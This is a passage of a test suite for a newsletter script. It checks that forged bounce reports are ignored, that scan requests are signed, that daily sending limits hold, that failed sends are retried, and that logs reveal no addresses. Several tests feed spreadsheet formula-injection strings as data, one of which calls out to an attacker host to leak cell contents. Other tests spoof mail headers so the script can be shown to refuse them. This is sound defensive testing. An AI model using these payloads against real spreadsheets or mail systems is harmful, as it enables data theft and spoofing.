    ['status fields in the text before the first part', { statusType: 'text/plain', preamble: ['Content-Type: message/delivery-status', '', 'Final-Recipient: rfc822; gone@x.io', 'Action: failed', 'Status: 5.1.1', ''] }],
    ['a report that never closes', { closing: [] }],
    ['a report with a fourth part', { extraParts: ['--b1', 'Content-Type: text/plain', '', 'more', ''] }],
    // Replayed with a second To line put above the signed one.
    ['a report about someone else’s mail with this script’s address added above theirs', { to: 'attacker@evil.example', outerExtra: ['To: updates@nidhi.today'] }],
    ['a report with this script’s address twice', { outerExtra: ['To: updates@nidhi.today'] }],
    // Replayed with a second type line put above the signed one, naming
    // another boundary, so the signed body would be cut up differently.
    ['a report with a second type line above its own', { outerExtra: ['Content-Type: multipart/report; boundary="b2"; report-type=delivery-status'] }],
    ['a report with its own type line twice', { outerExtra: ['Content-Type: multipart/report; boundary="b1"; report-type=delivery-status'] }],
    ['a returned mail whose sender only has this script’s address in its display name', { returnedFrom: '"<updates@nidhi.today>" <attacker@evil.example>' }],
    ['a returned mail from two senders', { returnedFrom: 'updates@nidhi.today, attacker@evil.example' }],
    ['a report that passed the sender policy but whose signature did not', { auth: ['Authentication-Results: mx.google.com; dkim=fail header.i=@googlemail.com; spf=pass smtp.mailfrom=googlemail.com; dmarc=pass (p=QUARANTINE) header.from=googlemail.com'] }],
    ['a report whose parts are in another order', { statusType: 'message/rfc822' }],
    ['a report built around a real reference, which Gmail did not find signed by googlemail.com', { auth: ['Authentication-Results: mx.google.com; dkim=pass header.i=@evil.example; spf=pass smtp.mailfrom=evil.example; dmarc=fail header.from=googlemail.com'] }],
    ['the same with no authentication result at all', { auth: [] }],
    ['the same with the forger’s own result below Gmail’s', { auth: ['Authentication-Results: mx.google.com; dkim=none; spf=fail smtp.mailfrom=evil.example; dmarc=fail header.from=googlemail.com', GOOGLE] }],
    ['the same with a result under another server’s name', { auth: [GOOGLE.replace('mx.google.com', 'mx.evil.example')] }],
    ['the same with a look-alike signing domain', { auth: ['Authentication-Results: mx.google.com; dkim=pass header.i=@googlemail.com.evil.example; dmarc=pass header.from=googlemail.com.evil.example'] }],
  ]) {
    it(`ignores ${what}`, () => {
      // A sign-up 13.5 days old: the mail that failed (2 days ago) is after it.
      const rows = subscribers();
      rows[1] = row('gone@x.io', 'confirmed', 13.5, { unsub: tok('2') });
      const ctx = load(rows);
      inbox(ctx, failed('gone@x.io', options));
      assert.equal(scan(ctx).marked_bounced, 0, what);
      untouched(ctx);
    });
  }

  it('reads a report whose parts are followed by text after the closing line', () => {
    const ctx = load(subscribers());
    inbox(ctx, failed('gone@x.io', { epilogue: ['This is an epilogue.', '--b1', 'Content-Type: message/delivery-status', '', 'Final-Recipient: rfc822; a@x.io', 'Action: failed', 'Status: 5.1.1', ''] }));
    assert.equal(scan(ctx).marked_bounced, 1);
    assert.equal(find(ctx, 'a@x.io')[1], 'confirmed', 'what follows the closing line is not read');
  });

  it('a reference does not outlive a re-subscription', () => {
    // The reader left and signed up again yesterday; a reference from a mail
    // of the earlier subscription (sent 2 days ago) is no longer honoured.
    const ctx = load([row('gone@x.io', 'pending', 1, { confirm: tok('1'), unsub: tok('2') })]);
    inbox(ctx, failed('gone@x.io', { ageDays: 0.5 }));
    assert.equal(scan(ctx).marked_bounced, 0);
    // One from the confirmation mail of the new sign-up is.
    inbox(ctx, failed('gone@x.io', { ageDays: 0.5, returnedRef: ref('gone@x.io', { sentDaysAgo: 1 }) }));
    assert.equal(scan(ctx).marked_bounced, 1);
  });

  it('accepts Gmail’s result when it is folded over lines and names the signing domain', () => {
    const ctx = load(subscribers());
    inbox(ctx, failed('gone@x.io', { auth: ['Authentication-Results: mx.google.com;\r\n       dkim=pass header.d=googlemail.com;\r\n       dmarc=pass (p=QUARANTINE) header.from=googlemail.com'] }));
    assert.equal(scan(ctx).marked_bounced, 1);
  });

  it('logs why a report from the delivery subsystem was passed over', () => {
    const ctx = load(subscribers());
    const logged = [];
    ctx.console.error = (m) => logged.push(String(m));
    inbox(ctx, failed('gone@x.io', { auth: [] }), failed('gone@x.io', { to: 'attacker@evil.example' }), failed('gone@x.io', { closing: [] }));
    assert.equal(scan(ctx).marked_bounced, 0);
    assert.equal(logged.length, 3);
    for (const line of logged) assert.match(line, /^\[newsletter\] bounce scan: a report from mailer-daemon@googlemail\.com was not acted on: /);
    assert.doesNotMatch(logged.join(' '), /gone@x\.io|attacker/, 'the log names no address');
  });

  it('logs a reason on every path that passes a report over', () => {
    const ctx = load(subscribers());
    const logged = [];
    ctx.console.error = (m) => logged.push(String(m));
    const unreadable = { ...failed('gone@x.io'), getRawContent: () => { throw new Error('gmail'); } };
    const headersOnly = { ...failed('gone@x.io'), getRawContent: () => 'From: mailer-daemon@googlemail.com' };
    const undated = { ...failed('gone@x.io'), getDate: () => { throw new Error('no date'); } };
    inbox(
      ctx, unreadable, headersOnly, undated,
      failed('gone@x.io', { outerExtra: ['Content-Type: multipart/report; boundary="b2"; report-type=delivery-status'] }),
      // A delay notice: a report, but of nothing permanent.
      report([['gone@x.io', 'delayed', '4.4.1']]),
      // The reference is for another address than the one that failed.
      failed('gone@x.io', { returnedRef: ref('a@x.io') }),
      // The returned mail is older than the 14 days.
      failed('gone@x.io', { returnedRef: ref('gone@x.io', { sentDaysAgo: 20 }) }),
      // The report is dated before the mail it returns.
      failed('gone@x.io', { ageDays: 3 }),
    );
    assert.equal(scan(ctx).marked_bounced, 0);
    untouched(ctx);
    assert.equal(logged.length, 8, logged.join('\n'));
    for (const line of logged) assert.match(line, /^\[newsletter\] bounce scan: a report from mailer-daemon@googlemail\.com was not acted on: /);
    assert.doesNotMatch(logged.join(' '), /@x\.io/, 'the log names no address');
  });

  it('a mail from anyone else, and an older message in a thread, are passed over without a line', () => {
    const ctx = load(subscribers());
    const logged = [];
    ctx.console.error = (m) => logged.push(String(m));
    inbox(ctx, failed('gone@x.io', { from: 'Someone <someone@evil.example>' }), failed('gone@x.io', { ageDays: 20 }));
    assert.equal(scan(ctx).marked_bounced, 0);
    assert.deepEqual(logged, []);
  });

  it('ignores a delay notice and a temporary failure', () => {
    const ctx = load(subscribers());
    inbox(ctx, report([['gone@x.io', 'delayed', '4.4.1']]), report([['gone@x.io', 'failed', '4.2.2']]));
    assert.equal(scan(ctx).marked_bounced, 0);
    untouched(ctx);
  });

  it('takes each recipient by its own block: one failure does not mark the others', () => {
    const ctx = load(subscribers());
    // One report, two recipients: a@x.io is only delayed, gone@x.io failed.
    // The returned mail is the one to gone@x.io.
    inbox(ctx, report([['a@x.io', 'delayed', '4.4.1'], ['gone@x.io', 'failed', '5.1.1']], { returned: 'gone@x.io', returnedRef: ref('gone@x.io') }));
    assert.equal(scan(ctx).marked_bounced, 1);
    assert.equal(find(ctx, 'a@x.io')[1], 'confirmed');
    assert.equal(find(ctx, 'gone@x.io')[1], 'bounced');
    // And a failed recipient whose reference is not the one in the returned mail is not taken.
    const other = load(subscribers());
    inbox(other, report([['a@x.io', 'failed', '5.1.1'], ['gone@x.io', 'failed', '5.1.1']], { returned: 'gone@x.io', returnedRef: ref('gone@x.io') }));
    assert.equal(scan(other).marked_bounced, 1);
    assert.equal(find(other, 'a@x.io')[1], 'confirmed');
  });

  it('does not read status fields written in the readable part or in the returned mail', () => {
    const ctx = load(subscribers());
    const fake = ['Final-Recipient: rfc822; gone@x.io', 'Action: failed', 'Status: 5.1.1'].join('\r\n');
    inbox(ctx,
      report([['stranger@elsewhere.io', 'failed', '5.1.1']], { readable: fake, returned: 'gone@x.io', returnedRef: ref('gone@x.io') }),
      report([['stranger@elsewhere.io', 'delayed', '4.0.0']], { returnedBody: fake, returned: 'gone@x.io', returnedRef: ref('gone@x.io') }),
    );
    assert.equal(scan(ctx).marked_bounced, 0);
    untouched(ctx);
  });

  it('reads only messages from the last 14 days, even in a thread the search returned', () => {
    const ctx = load([row('gone@x.io', 'confirmed', 60, { unsub: tok('2') })]);
    ctx.GmailApp.search = (_q, start) => (start === 0 ? [{ getMessages: () => [failed('gone@x.io', { ageDays: 20 })] }] : []);
    assert.equal(scan(ctx).marked_bounced, 0);
    ctx.GmailApp.search = (_q, start) => (start === 0 ? [{ getMessages: () => [failed('gone@x.io', { ageDays: 20 }), failed('gone@x.io', { ageDays: 2 })] }] : []);
    assert.equal(scan(ctx).marked_bounced, 1);
  });

  it('reads every page of reports', () => {
    const ctx = load(subscribers());
    const filler = Array.from({ length: 100 }, () => ({ getMessages: () => [failed('nobody@elsewhere.io')] }));
    const starts = [];
    ctx.GmailApp.search = (_q, start) => { starts.push(start); return start === 0 ? filler : start === 100 ? [{ getMessages: () => [failed('gone@x.io')] }] : []; };
    assert.equal(scan(ctx).marked_bounced, 1);
    assert.deepEqual(starts, [0, 100]);
  });

  it('needs a signature over the action and the time, made within five minutes', () => {
    const ctx = load(subscribers());
    assert.equal(scan(ctx).ok, true);
    const late = String(Math.floor(NOW / 1000) - 301);
    const early = String(Math.floor(NOW / 1000) + 301);
    for (const [ts, sig] of [
      [TS, sign('scan_bounces')], // the old fixed signature, as seen in a log
      [late, sign(`scan_bounces:${late}`)],
      [early, sign(`scan_bounces:${early}`)],
      [TS, sign(`scan_bounces:${late}`)],
      ['', sign('scan_bounces:')],
      ['not-a-time', sign('scan_bounces:not-a-time')],
      [TS, 'f'.repeat(64)],
    ]) {
      assert.deepEqual(scan(ctx, ts, sig), { ok: false, error: 'bad_signature' }, `${ts} ${sig.slice(0, 8)}`);
    }
    const edge = String(Math.floor(NOW / 1000) - 299);
    assert.equal(scan(ctx, edge, sign(`scan_bounces:${edge}`)).ok, true);
  });

  it('says nothing about why the inbox could not be read', () => {
    const ctx = load(subscribers());
    ctx.GmailApp.search = () => { throw new Error('Service invoked too many times for one day: gmail (updates@nidhi.today)'); };
    assert.deepEqual(scan(ctx), { ok: false, error: 'gmail_search_failed' });
  });
});

describe('newsletter.gs: what a request can make it write, send or say', () => {
  const sub = (ctx, fields) => json(ctx.doPost(req({ action: 'subscribe', ...fields })));

  it('a repeat within six hours sends no second mail and keeps the first link working', () => {
    const ctx = load();
    assert.deepEqual(sub(ctx, { email: 'new@x.io' }), { ok: true });
    const first = find(ctx, 'new@x.io')[6];
    for (let i = 0; i < 5; i++) assert.deepEqual(sub(ctx, { email: 'new@x.io' }), { ok: true });
    assert.deepEqual(ctx.rec.mails, ['new@x.io']);
    assert.equal(find(ctx, 'new@x.io')[6], first);
    assert.deepEqual(emails(ctx), ['new@x.io']);
    // Five hours on: still inside the window.
    const young = load([row('p@x.io', 'pending', 5 / 24, { confirm: tok('1'), unsub: tok('2') })]);
    sub(young, { email: 'p@x.io' });
    assert.deepEqual([young.rec.mails, find(young, 'p@x.io')[6]], [[], tok('1')]);
    // Seven hours on: a new mail, with the same link.
    const old = load([row('p@x.io', 'pending', 7 / 24, { confirm: tok('1'), unsub: tok('2') })]);
    sub(old, { email: 'p@x.io' });
    assert.deepEqual(old.rec.mails, ['p@x.io']);
    assert.equal(find(old, 'p@x.io')[6], tok('1'));
    // And the wait starts again from that mail, not from the sign-up.
    sub(old, { email: 'p@x.io' });
    assert.deepEqual(old.rec.mails, ['p@x.io']);
  });

  it('past the day’s limit a request changes nothing: no row, no mail, and a waiting reader’s link still works', () => {
    const ctx = load([row('waiting@x.io', 'pending', 1, { confirm: tok('1'), unsub: tok('2') })]);
    vm.runInContext('MAX_CONFIRMATIONS_PER_DAY_ = 2;', ctx);
    for (const email of ['a@x.io', 'b@x.io']) assert.deepEqual(sub(ctx, { email }), { ok: true });
    // Past the limit the reply says so (#342), the same for every address.
    for (const email of ['c@x.io', 'd@x.io', 'a@x.io']) assert.deepEqual(sub(ctx, { email }), { ok: false, error: 'busy' });
    assert.deepEqual(ctx.rec.mails, ['a@x.io', 'b@x.io']);
    assert.deepEqual(emails(ctx), ['waiting@x.io', 'a@x.io', 'b@x.io']);
    // Someone else submits the waiting reader's address after the limit: their row is untouched.
    const before = JSON.stringify(find(ctx, 'waiting@x.io'));
    assert.deepEqual(sub(ctx, { email: 'waiting@x.io' }), { ok: false, error: 'busy' });
    assert.equal(JSON.stringify(find(ctx, 'waiting@x.io')), before);
    ctx.doPost(req({ action: 'confirm', t: tok('1') }));
    assert.equal(find(ctx, 'waiting@x.io')[1], 'confirmed');
  });

  it('the limit is per UTC day: the next day starts from nothing and drops the old count', () => {
    const ctx = load();
    vm.runInContext('MAX_CONFIRMATIONS_PER_DAY_ = 1;', ctx);
    sub(ctx, { email: 'a@x.io' });
    sub(ctx, { email: 'b@x.io' });
    assert.deepEqual(ctx.rec.mails, ['a@x.io']);
    assert.deepEqual(Object.keys(ctx.rec.props).filter((k) => k.startsWith('confirm_mails:')), ['confirm_mails:2026-11-10']);
    // The script's clock moves to the next day.
    const next = NOW + DAY;
    vm.runInContext(`Date = class extends Date { constructor(...a) { if (a.length) super(...a); else super(${next}); } static now() { return ${next}; } };`, ctx);
    sub(ctx, { email: 'b@x.io' });
    assert.deepEqual(ctx.rec.mails, ['a@x.io', 'b@x.io']);
    assert.deepEqual(Object.keys(ctx.rec.props).filter((k) => k.startsWith('confirm_mails:')), ['confirm_mails:2026-11-11']);
  });

  it('a request that waited for the lock across midnight counts against the new day and wipes nothing', () => {
    const ctx = load();
    vm.runInContext('MAX_CONFIRMATIONS_PER_DAY_ = 2;', ctx);
    // The clock passes midnight while the request waits for the lock: it
    // arrived on Nov 10, and takes the lock on Nov 11.
    const midnight = Date.parse('2026-11-11T00:00:00Z');
    const lock = ctx.LockService.getScriptLock;
    let clock = midnight - 1000;
    vm.runInContext('Date = class extends Date { constructor(...a) { if (a.length) super(...a); else super(clock()); } static now() { return clock(); } };', Object.assign(ctx, { clock: () => clock }));
    ctx.LockService.getScriptLock = () => { const l = lock(); const take = l.tryLock; l.tryLock = (ms) => { clock = midnight + 1000; return take(ms); }; return l; };
    ctx.rec.props['confirm_mails:2026-11-11'] = '1'; // someone was already counted today
    sub(ctx, { email: 'late@x.io' });
    assert.equal(ctx.rec.props['confirm_mails:2026-11-11'], '2', 'counted against the day the lock was taken');
    assert.equal('confirm_mails:2026-11-10' in ctx.rec.props, false);
    sub(ctx, { email: 'over@x.io' });
    assert.deepEqual(ctx.rec.mails, ['late@x.io'], 'the limit of 2 holds');
  });

  it('two days of confirmations, reminders and welcomes leave room for a lesson', () => {
    const ctx = load();
    const [confirmations, reminders, welcomes, quota] = ['MAX_CONFIRMATIONS_PER_DAY_', 'MAX_REMINDERS_PER_DAY_', 'MAX_WELCOMES_PER_DAY_', 'QUOTA_DAILY_RECIPIENTS'].map((name) => vm.runInContext(name, ctx));
    assert.ok(2 * (confirmations + reminders + welcomes) + 900 <= quota, `2 x ${confirmations + reminders + welcomes} + a list of 900 must fit in ${quota}`);
  });

  it('reminders stop at their own daily limit, and the readers left out are reminded by a later run', () => {
    const due = ['a@x.io', 'b@x.io', 'c@x.io'].map((email, i) => row(email, 'pending', 4, { confirm: tok(String(i + 1)) }));
    const ctx = load(due);
    vm.runInContext('MAX_REMINDERS_PER_DAY_ = 2;', ctx);
    assert.equal(json(ctx.handleRemindPending()).reminded, 2);
    assert.deepEqual(ctx.rec.mails, ['a@x.io', 'b@x.io']);
    assert.equal(find(ctx, 'c@x.io')[8], '', 'not stamped, so still due');
    // The same day: nothing more. The next day: the one left out.
    assert.equal(json(ctx.handleRemindPending()).reminded, 0);
    const next = NOW + DAY;
    vm.runInContext(`Date = class extends Date { constructor(...a) { if (a.length) super(...a); else super(${next}); } static now() { return ${next}; } };`, ctx);
    assert.equal(json(ctx.handleRemindPending()).reminded, 1);
    assert.deepEqual(ctx.rec.mails, ['a@x.io', 'b@x.io', 'c@x.io']);
  });

  it('welcome mails stop at their own daily limit; the reader is confirmed all the same', () => {
    const ctx = load([
      row('a@x.io', 'pending', 1, { confirm: tok('1'), unsub: tok('2') }),
      row('b@x.io', 'pending', 1, { confirm: tok('3'), unsub: tok('4') }),
    ]);
    vm.runInContext('MAX_WELCOMES_PER_DAY_ = 1;', ctx);
    ctx.doPost(req({ action: 'confirm', t: tok('1') }));
    ctx.doPost(req({ action: 'confirm', t: tok('3') }));
    assert.deepEqual(ctx.rec.mails, ['a@x.io']);
    assert.deepEqual([find(ctx, 'a@x.io')[1], find(ctx, 'b@x.io')[1]], ['confirmed', 'confirmed']);
  });

  it('keeps only a site path as the source', () => {
    const ctx = load();
    const cases = [
      ['a@x.io', '/blog/a-lesson/', '/blog/a-lesson/'],
      ['b@x.io', '/hi/free/loan-comparison/', '/hi/free/loan-comparison/'],
      ['c@x.io', '=IMPORTDATA("https://attacker.example/?"&A2)', ''],
      ['d@x.io', '+1+1', ''],
      ['e@x.io', '@SUM(A1:A9)', ''],
      ['f@x.io', '/blog/?q=<script>', ''],
      ['g@x.io', `/${'a'.repeat(300)}`, ''],
      ['h@x.io', 'https://example.com/', ''],
      ['i@x.io', undefined, ''],
      ['j@x.io', '/blog/\n', ''],
      ['k@x.io', '/blog/\r\n=1+1', ''],
    ];
    for (const [email, source] of cases) sub(ctx, { email, source });
    for (const [email, , kept] of cases) assert.equal(find(ctx, email)[2], kept, String(email));
  });

  it('refuses an address that a spreadsheet would read as a formula, or that is not one address', () => {
    const ctx = load();
    for (const email of [
      '=importdata("https://x.example/?a@b.c"&a2)', '=1+1@x.io', '+cmd@x.io', '-2+3@x.io', '@sum@x.io',
      'a"b@x.io', 'a(b)@x.io', 'a@x.io\n=1+1', 'a@x.io\t=1+1', 'a@x.io, b@y.io', 'a b@x.io', 'a@b', 'plain', `${'a'.repeat(250)}@x.io`,
    ]) {
      assert.deepEqual(sub(ctx, { email }), { ok: false, error: 'invalid_email' }, email);
    }
    assert.deepEqual(emails(ctx), []);
    assert.deepEqual(ctx.rec.mails, []);
    // White space around an address is trimmed, as it always was.
    assert.deepEqual(sub(ctx, { email: ' Reader@x.io\n' }), { ok: true });
    assert.deepEqual(emails(ctx), ['reader@x.io']);
  });

  it('still takes ordinary addresses, tags, subdomains and other scripts', () => {
    const ctx = load();
    const good = ['a@x.io', 'first.last+tag@mail.example.co.uk', 'user_name-1@sub-domain.example.org', "o'brien@example.ie", 'रमेश@उदाहरण.भारत', 'jörg@müller.de'];
    for (const email of good) assert.deepEqual(sub(ctx, { email }), { ok: true }, email);
    assert.deepEqual(emails(ctx), good);
  });

  it('health says ok or not, and nothing about the sheet or the account', () => {
    const ctx = load([row('a@x.io', 'confirmed', 3, { unsub: tok('1') })]);
    Object.assign(ctx.rec.props, { FROM_NAME: 'nidhi', SITE_URL: 'https://nidhi.today', remind_last_run: String(vm.runInContext('Date.now()', ctx) - 60 * 60 * 1000) });
    const out = json(ctx.doGet(req({ action: 'health' })));
    assert.deepEqual(out, { ok: true, version: ctx.VERSION, checks: {
      script_properties: { ok: true }, web_app_url: { ok: true }, gmail_advanced_service: { ok: true },
      sheet_access: { ok: true }, from_email_sendable: { ok: true }, signup_notice: { ok: true },
      reminder_trigger: { ok: true }, reminder_ran: { ok: true },
    } });
    assert.match(out.version, /^[0-9a-f]{12}$/);
    // Nothing but the check names: no address, no sheet name or size, no web app address.
    assert.doesNotMatch(JSON.stringify(out), /@|nidhi|rows|example\.invalid|"tab"/i);
  });

  it('health fails when the reminder trigger is missing or has not run for three hours (#443)', () => {
    const ctx = load();
    Object.assign(ctx.rec.props, { FROM_NAME: 'nidhi', SITE_URL: 'https://nidhi.today' });
    const health = () => json(ctx.doGet(req({ action: 'health' })));
    assert.deepEqual(health().checks.reminder_ran, { ok: false }, 'never ran');
    ctx.rec.props.remind_last_run = String(vm.runInContext('Date.now()', ctx) - 3.5 * 60 * 60 * 1000);
    assert.deepEqual(health().checks.reminder_ran, { ok: false }, 'too long ago');
    ctx.handleRemindPending();
    assert.deepEqual(health().checks.reminder_ran, { ok: true }, 'a run stamps the time');
    assert.equal(health().ok, true);
    ctx.rec.triggers = [];
    assert.deepEqual(health().checks.reminder_trigger, { ok: false });
    assert.equal(health().ok, false);
  });

  it('installReminderTrigger leaves one hourly trigger however often it runs, and runs once', () => {
    const ctx = load();
    ctx.rec.triggers = ['handleRemindPending', 'handleRemindPending', 'somethingElse'];
    ctx.installReminderTrigger();
    ctx.installReminderTrigger();
    assert.deepEqual(ctx.rec.triggers.sort(), ['handleRemindPending', 'somethingElse']);
    assert.equal(ctx.rec.triggerHours, 1);
    assert.ok(Number(ctx.rec.props.remind_last_run) > 0, 'the first run happened');
  });

  it('a failing check, and any other error, says nothing about why', () => {
    const ctx = load();
    ctx.rec.props.FROM_EMAIL = 'someone-else@example.com';
    const health = json(ctx.doGet(req({ action: 'health' })));
    assert.deepEqual(health.checks.from_email_sendable, { ok: false });
    assert.equal(health.ok, false);
    assert.doesNotMatch(JSON.stringify(health), /someone-else|updates@|alias/i);

    delete ctx.rec.props.SHEET_ID;
    ctx.CONFIG_CACHE_ = null; // as the next execution would read it
    const post = ctx.doPost(req({ action: 'subscribe', email: 'a@x.io' }));
    assert.deepEqual(json(post), { ok: false, error: 'error' });
    const get = ctx.doGet(req({ action: 'confirm', t: tok('1') }));
    assert.doesNotMatch(get.html, /SHEET_ID|script property|Missing/);
    assert.match(get.html, /Something went wrong/);
  });

  it('send_post does not name the account when its address cannot send', () => {
    const ctx = load([row('a@x.io', 'confirmed', 3, { unsub: tok('1') })]);
    ctx.rec.props.FROM_EMAIL = 'someone-else@example.com';
    const body = JSON.stringify({ guid: 'g', subject: 'S', html: 'h', text: 't' });
    assert.deepEqual(json(ctx.doPost(req({ action: 'send_post', sig: sign(body) }, body))), { ok: false, error: 'from_email_not_sendable' });
  });

  it('the count token is read from the body only, and not hashed when too long', () => {
    const TOKEN = 'a-test-count-token';
    const ctx = load([row('a@x.io', 'confirmed', 3, { unsub: tok('1') }), row('b@x.io', 'pending', 1, { confirm: tok('2') })]);
    vm.runInContext(`COUNT_TOKEN_SHA256_ = '${crypto.createHash('sha256').update(TOKEN).digest('hex')}';`, ctx);
    const inBody = (fields) => ({ parameter: fields, postData: { contents: new URLSearchParams(fields).toString() } });
    assert.deepEqual(json(ctx.doPost(inBody({ action: 'count', token: TOKEN }))), { ok: true, count: 1 });
    // In the address only: refused.
    assert.deepEqual(json(ctx.doPost({ parameter: { action: 'count', token: TOKEN }, postData: { contents: 'action=count' } })), { ok: false, error: 'forbidden' });
    let hashed = 0;
    const digest = ctx.Utilities.computeDigest;
    ctx.Utilities.computeDigest = (...a) => { hashed++; return digest(...a); };
    assert.deepEqual(json(ctx.doPost(inBody({ action: 'count', token: 'x'.repeat(129) }))), { ok: false, error: 'forbidden' });
    assert.equal(hashed, 0);
  });
});

describe('newsletter.gs: a send that fails is stopped, retried or given up, never skipped (#437)', () => {
  const GUID = 'https://nidhi.today/blog/x/';
  const body = JSON.stringify({ guid: GUID, subject: 'S', html: '<p>{{UNSUBSCRIBE_URL}}</p>', text: 't', url: 'u' });
  const send = (ctx) => json(ctx.doPost(req({ action: 'send_post', sig: sign(body) }, body)));
  const readers = (n) => Array.from({ length: n }, (_, i) => row(`r${i}@x.io`, 'confirmed', 30, { unsub: tok(String(i)) }));
  /** Moves the script's clock on by `ms`. */
  const later = (ctx, ms) => {
    const t = ctx.Date.now() + ms;
    vm.runInContext(`Date = class extends Date { constructor(...a) { if (a.length) super(...a); else super(${t}); } static now() { return ${t}; } };`, ctx);
  };
  const failFor = (ctx, plan) => { ctx.rec.onSend = (to) => { const m = plan[to]; if (m && m.length) throw new Error(m.shift()); }; };
  const done = (ctx) => Boolean(ctx.rec.props[`sent_guid:${GUID}`]);
  const state = (ctx) => JSON.stringify(Object.fromEntries(Object.entries(ctx.rec.props).filter(([k]) => /^send_(retry|progress):/.test(k))));

  for (const [message, kind] of [
    ['Service invoked too many times for one day: email.', 'quota'],
    ['User-rate limit exceeded', 'rate_limited'],
    ['Service unavailable: Gmail', 'unavailable'],
    ['Authorization is required to perform that action.', 'auth'],
  ]) {
    it(`a ${kind} error stops the run before that reader, and the next run starts from them`, () => {
      const ctx = load(readers(4));
      failFor(ctx, { 'r2@x.io': [message] });
      const first = send(ctx);
      assert.equal(first.partial, true);
      assert.equal(first.stopped, kind);
      assert.deepEqual(ctx.rec.mails, ['r0@x.io', 'r1@x.io']);
      assert.equal(done(ctx), false);
      assert.deepEqual(send(ctx), { ok: true, sent: 2, failed: 0, skipped_already_sent: 2 });
      assert.deepEqual(ctx.rec.mails, ['r0@x.io', 'r1@x.io', 'r2@x.io', 'r3@x.io'], 'nobody skipped, nobody mailed twice');
      assert.equal(done(ctx), true);
      assert.equal(state(ctx), '{}', 'nothing is left behind');
    });
  }

  it('an address the mail service refuses is given up at once, and the post is finished', () => {
    const ctx = load(readers(3));
    failFor(ctx, { 'r1@x.io': ['Invalid To header'] });
    assert.deepEqual(send(ctx), { ok: true, sent: 2, failed: 1, skipped_already_sent: 0 });
    assert.equal(done(ctx), true);
  });

  it('an unknown error is tried again on a later run, not in the same one', () => {
    const ctx = load(readers(3));
    failFor(ctx, { 'r1@x.io': ['Something new'] });
    const first = send(ctx);
    assert.deepEqual([first.stopped, first.retry_waiting, first.sent], ['retry_waiting', 1, 2]);
    assert.equal(done(ctx), false);
    // Ten minutes on: too soon, nothing is sent.
    later(ctx, 10 * 60 * 1000);
    assert.equal(send(ctx).stopped, 'retry_waiting');
    assert.deepEqual(ctx.rec.mails, ['r0@x.io', 'r2@x.io']);
    later(ctx, 30 * 60 * 1000);
    assert.deepEqual(send(ctx), { ok: true, sent: 1, failed: 0, skipped_already_sent: 0 });
    assert.deepEqual(ctx.rec.mails, ['r0@x.io', 'r2@x.io', 'r1@x.io']);
    assert.equal(done(ctx), true);
    assert.equal(state(ctx), '{}');
  });

  it('an unknown error three times over gives that reader up', () => {
    const ctx = load(readers(2));
    failFor(ctx, { 'r0@x.io': ['odd', 'odd', 'odd', 'odd'] });
    send(ctx);
    later(ctx, 31 * 60 * 1000);
    send(ctx);
    later(ctx, 31 * 60 * 1000);
    assert.deepEqual(send(ctx), { ok: true, sent: 0, failed: 1, skipped_already_sent: 0 });
    assert.deepEqual(ctx.rec.mails, ['r1@x.io']);
    assert.equal(done(ctx), true);
  });

  it('three unknown errors in a row stop the run before the first of them, charging nobody', () => {
    const ctx = load(readers(5));
    failFor(ctx, { 'r1@x.io': ['odd'], 'r2@x.io': ['odd'], 'r3@x.io': ['odd'] });
    const first = send(ctx);
    assert.equal(first.stopped, 'other_streak');
    assert.deepEqual(ctx.rec.mails, ['r0@x.io']);
    assert.equal(JSON.parse(ctx.rec.props[`send_retry:${GUID}`]).r && Object.keys(JSON.parse(ctx.rec.props[`send_retry:${GUID}`]).r).length, 0);
    assert.equal(ctx.rec.props[`send_progress:${GUID}`], 'r0@x.io');
    assert.deepEqual(send(ctx), { ok: true, sent: 4, failed: 0, skipped_already_sent: 1 });
  });

  it('a streak cut across two runs is still not charged', () => {
    const ctx = load(readers(5));
    failFor(ctx, { 'r1@x.io': ['odd'], 'r2@x.io': ['Service unavailable', 'odd'], 'r3@x.io': ['odd'] });
    assert.equal(send(ctx).stopped, 'unavailable');
    assert.equal(send(ctx).stopped, 'other_streak');
    const retry = JSON.parse(ctx.rec.props[`send_retry:${GUID}`]);
    assert.deepEqual(Object.keys(retry.r), [], 'the charge from the first run is taken back too');
    assert.equal(ctx.rec.props[`send_progress:${GUID}`], 'r0@x.io');
  });

  it('a reader waiting for a retry who unsubscribes is not mailed again', () => {
    const ctx = load(readers(2));
    failFor(ctx, { 'r0@x.io': ['odd'] });
    send(ctx);
    ctx.rec.rows.find((r) => r[0] === 'r0@x.io')[1] = 'unsubscribed';
    later(ctx, 31 * 60 * 1000);
    assert.deepEqual(send(ctx), { ok: true, sent: 0, failed: 0, skipped_already_sent: 0 });
    assert.deepEqual(ctx.rec.mails, ['r1@x.io']);
  });

  it('what is kept about a failed reader holds no part of the address, and no error text', () => {
    const ctx = load(readers(3));
    failFor(ctx, { 'r1@x.io': ['odd thing about r1@x.io'], 'r2@x.io': ['Invalid To header: r2@x.io'] });
    send(ctx);
    const kept = ctx.rec.props[`send_retry:${GUID}`];
    assert.ok(kept);
    assert.doesNotMatch(kept, /@|r1|r2|x\.io|odd|Invalid/);
  });

  it('the log names the kind and hides the address and any token', () => {
    const ctx = load(readers(1));
    const logged = [];
    ctx.console.warn = (...a) => logged.push(a.join(' '));
    failFor(ctx, { 'r0@x.io': [`odd for r0@x.io with ${'k'.repeat(40)}`] });
    send(ctx);
    assert.match(logged.join('\n'), /\(other\)/);
    assert.doesNotMatch(logged.join('\n'), /r0@x\.io|kkkkkkkkkkkk/);
  });

  it('when the records would not fit, the run stops without moving on or finishing', () => {
    const ctx = load(readers(3));
    vm.runInContext('SEND_RETRY_MAX_BYTES_ = 10;', ctx);
    failFor(ctx, { 'r1@x.io': ['Invalid To header'] });
    const out = send(ctx);
    assert.equal(out.stopped, 'storage_full');
    assert.equal(done(ctx), false);
    assert.notEqual(ctx.rec.props[`send_progress:${GUID}`], 'r1@x.io', 'the marker did not pass the reader whose record was lost');
  });

  it('reports the quota, failure kinds and completed batch under one service ID', () => {
    const ctx = load(readers(4));
    ctx.QUOTA_DAILY_RECIPIENTS = 5; // Four readers reach the 80% warning.
    ctx.rec.props.POSTHOG_API_KEY = 'phc_test_key';
    const sent = [];
    ctx.UrlFetchApp.fetch = (_url, options) => { sent.push(JSON.parse(options.payload)); return {}; };
    failFor(ctx, { 'r0@x.io': ['Invalid To header'], 'r1@x.io': ['Invalid To header'], 'r2@x.io': ['Invalid To header'] });
    send(ctx);
    const failed = sent.filter((e) => e.event === 'blog_newsletter_send_failed');
    assert.deepEqual(sent.map(e => e.event).sort(), [
      'blog_newsletter_quota_warning', 'blog_newsletter_send_failed', 'blog_newsletter_sent',
    ]);
    for (const event of sent) {
      assert.equal(event.distinct_id, 'newsletter-dispatch');
